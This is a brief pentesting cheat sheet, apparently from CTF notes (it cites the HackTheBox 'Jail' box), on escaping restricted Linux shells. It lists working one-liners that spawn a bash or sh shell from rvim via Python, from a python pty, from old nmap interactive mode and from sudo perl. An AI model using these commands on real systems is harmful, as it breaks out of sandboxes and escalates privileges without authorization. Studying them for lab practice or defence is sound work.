## Goals
* To excapse from restricted Linux shell
* Execute commands from vim: https://www.linux.com/tutorials/vim-tips-working-external-commands/
* Ref: https://fireshellsecurity.team/restricted-linux-shell-escaping-techniques/

## Run vrim and excapse to shell
* `sudo -u adm /usr/bin/rvim /var/www/html/jailuser/dev/jail.c`
* `:python import pty; pty.spawn("/bin/bash");`
* More from https://reboare.github.io/htb/htb-jail.html

Or
* `:py import os`
* `:py os.system("/bin/bash")`

## If in limited bash shell
* `python -c "import pty; pty.spawn('/bin/bash')"`

## Run old nmap in interactive mode
* `nmap --interactive`
![image](https://user-images.githubusercontent.com/55306768/72060796-4134fa00-3307-11ea-96e9-d45662418843.png)

## Vim basic
* https://null-byte.wonderhowto.com/how-to/use-misconfigured-suid-bit-escalate-privileges-get-root-0173929/

## Run shell from Perl
* `sudo /usr/bin/perl -e 'exec "/bin/sh";'`

